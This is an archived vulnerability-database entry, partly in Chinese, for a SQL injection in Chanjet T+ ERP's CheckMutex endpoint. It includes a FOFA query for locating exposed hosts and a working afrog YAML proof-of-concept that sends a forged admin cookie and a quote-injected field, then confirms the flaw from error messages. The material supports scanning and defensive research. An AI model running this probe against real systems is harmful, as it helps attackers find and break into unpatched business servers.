---
title: 'chanjet-tplus-checkmutex-sqli: Chanjet Tplus CheckMutex SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: chanjet-tplus-checkmutex
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/chanjet-tplus-checkmutex-sqli.yaml
biupoc_url: https://poc.biu.life/ti/NdmkASpe9tT9qmkXq41QLsGaHKy7kKD7aAvcRu5hki5izYcTSbWoSz9S_NmFNlBNrviAyRBccEQuz0wMe9AWAuaLTX9F8X3ylyel7FJvLRl3
references:
- https://www.sentinelone.com/vulnerability-database/cve-2025-14190/
- https://s4e.io/tools/chanjet-tplus-sql-injection
- https://dev.to/sharon_42e16b8da44dabde6d/critical-sql-injection-in-chanjet-t-erp-could-lead-to-rce-5c34
- https://cn-sec.com/archives/2108255.html
- https://cn-sec.com/archives/2578791.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/chanjet-tplus/chanjet-crm-sqli.yaml
- https://vuldb.com/?submit.699144
- https://github.com/myh0st/scripts/blob/master/yonyou-chanjet-tplus-checkmutex-sqli.py
- https://viz.greynoise.io/tags/chanjet-tplus-checkmutex-sql-injection-exploit-attempt
---

# chanjet-tplus-checkmutex-sqli: Chanjet Tplus CheckMutex SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NdmkASpe9tT9qmkXq41QLsGaHKy7kKD7aAvcRu5hki5izYcTSbWoSz9S_NmFNlBNrviAyRBccEQuz0wMe9AWAuaLTX9F8X3ylyel7FJvLRl3) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：chanjet-tplus-checkmutex
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="畅捷通-TPlus"

## PoC

```yaml
id: chanjet-tplus-checkmutex-sqli

info:
  name: Chanjet Tplus CheckMutex SQL Injection
  author: xpoc
  severity: high
  verified: true
  description: |-
    fofa: app="畅捷通-TPlus"
  reference:
    - https://mp.weixin.qq.com/s/GS5_QfH3AmaHuCbkiomJFg
  tags: chanjet,tplus,sqli
  created: 2023/06/22

set:
  rand: randomInt(5,10)
rules:
  r0:
    request:
      method: POST
      path: /tplus/ajaxpro/Ufida.T.SM.UIP.MultiCompanyController,Ufida.T.SM.UIP.ashx?method=CheckMutex
      headers:
        Content-Type: text/plain
        Cookie: ASP.NET_SessionId=; sid=admin
      body: |
        {"accNum": "{{rand}}'", "functionTag": "SYS0104", "url": ""}
    expression: (response.body.bcontains(b'附近有语法错误') && response.body.bcontains(b'order by begintime')) || (response.body.bcontains(b'Syntax error') && response.body.bcontains(b'order by begintime'))
expression: r0()
```

独立文件：[`pocs/2025/2025_chanjet-tplus-checkmutex-sqli-chanjet-tplus-checkmutex-sql-injection.yaml`](../../pocs/2025/2025_chanjet-tplus-checkmutex-sqli-chanjet-tplus-checkmutex-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/chanjet-tplus-checkmutex-sqli.yaml
- https://www.sentinelone.com/vulnerability-database/cve-2025-14190/
- https://s4e.io/tools/chanjet-tplus-sql-injection
- https://dev.to/sharon_42e16b8da44dabde6d/critical-sql-injection-in-chanjet-t-erp-could-lead-to-rce-5c34
- https://cn-sec.com/archives/2108255.html
- https://cn-sec.com/archives/2578791.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/chanjet-tplus/chanjet-crm-sqli.yaml
- https://vuldb.com/?submit.699144
- https://github.com/myh0st/scripts/blob/master/yonyou-chanjet-tplus-checkmutex-sqli.py
- https://viz.greynoise.io/tags/chanjet-tplus-checkmutex-sql-injection-exploit-attempt
